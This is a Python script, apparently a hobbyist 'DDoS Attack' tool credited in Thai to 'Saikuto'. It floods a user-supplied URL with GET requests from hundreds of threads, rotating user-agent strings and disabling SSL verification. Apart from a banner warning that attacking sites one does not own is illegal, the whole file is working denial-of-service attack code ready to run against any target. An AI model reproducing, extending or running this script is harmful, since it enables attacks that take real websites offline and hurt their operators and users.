import requests
import threading
import time
import os
import random

try:
    from colorama import Fore, init
    import pyfiglet
except ImportError:
    print("Some libraries are not installed. Please run: pip install requests colorama pyfiglet")
    exit()

# Initialize colorama
init(autoreset=True)

# --- Configuration ---
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:53.0) Gecko/20100101 Firefox/53.0",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/51.0.2704.79 Safari/537.36 Edge/14.14393",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_5) AppleWebKit/603.2.4 (KHTML, like Gecko) Version/10.1.1 Safari/603.2.4",
    "Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:53.0) Gecko/20100101 Firefox/53.0",
]

# --- Global State & Threading Lock ---
requests_sent = 0
stop_attack = False
lock = threading.Lock()

def display_banner():
    """Displays the hacker-style banner."""
    os.system('cls' if os.name == 'nt' else 'clear')
    banner_text = pyfiglet.figlet_format("DDoS Attack", font="slant")
    print(Fore.RED + banner_text)
    print(Fore.YELLOW + "=" * 60)
    print(Fore.YELLOW + "      ผู้สร้าง Saikuto")
    print(Fore.YELLOW + "      Version: 2.0 (Thread-Safe)")
    print(Fore.YELLOW + "      โปรแกรมยิง DDOSV2")
    print(Fore.YELLOW + "=" * 60)
    # Enhanced warning message for clarity and impact
    print(Fore.RED + "\n************************************************************")
    print(Fore.RED + "*  WARNING: Attacking websites you do not own is ILLEGAL.  *")
    print(Fore.RED + "************************************************************\n")

def attack(target_url, thread_id):
    """The main attack function executed by each thread."""
    global requests_sent
    
    while not stop_attack:
        try:
            headers = {'User-Agent': random.choice(USER_AGENTS)}
            # Added verify=False to bypass SSL certificate verification for flexibility
            response = requests.get(target_url, headers=headers, timeout=5, verify=False)
            
            # Use lock to ensure thread-safe operations on shared resources
            with lock:
                requests_sent += 1
                print(f"{Fore.CYAN}Thread-{thread_id}: {Fore.GREEN}Request sent to {target_url} | Status: {response.status_code} | Total Sent: {requests_sent}")

        except requests.exceptions.RequestException as e:
            # Also lock the error printing to prevent garbled output
            with lock:
                print(f"{Fore.CYAN}Thread-{thread_id}: {Fore.RED}Error connecting to {target_url} | {e}")
        
        time.sleep(0.01) # Small delay to prevent pure CPU lock

def main():
    """Main function to set up and run the attack."""
    global stop_attack
    display_banner()

    try:
        target_url = input(Fore.GREEN + "Enter target URL (e.g., http://example.com): ")
        if not target_url.startswith(('http://', 'https://')):
            print(Fore.RED + "Invalid URL. Please include http:// or https://")
            return

        # Robust thread count input validation
        while True:
            try:
                thread_count_str = input(Fore.GREEN + "Enter number of threads (e.g., 500): ")
                thread_count = int(thread_count_str)
                if thread_count > 0:
                    break
                else:
                    print(Fore.RED + "Number of threads must be a positive integer.")
            except ValueError:
                print(Fore.RED + "Invalid input. Please enter a valid number.")

    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}Setup cancelled. Exiting.")
        return

    print(Fore.YELLOW + f"\nStarting attack on {target_url} with {thread_count} threads...")
    print(Fore.YELLOW + "Press Ctrl+C to stop the attack.")
    time.sleep(3)

    threads = []
    for i in range(thread_count):
        thread = threading.Thread(target=attack, args=(target_url, i + 1))
        thread.daemon = True
        threads.append(thread)
        thread.start()

    try:
        # Keep the main thread alive to listen for Ctrl+C
        while any(t.is_alive() for t in threads):
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n" + Fore.RED + "Stopping attack...")
        stop_attack = True
        # Wait for threads to finish their current request
        for thread in threads:
            thread.join(timeout=1.0)
        print(Fore.GREEN + "Attack stopped.")
        print(f"Total requests sent: {requests_sent}")

if __name__ == "__main__":
    # Suppress InsecureRequestWarning for sites with SSL issues
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    main()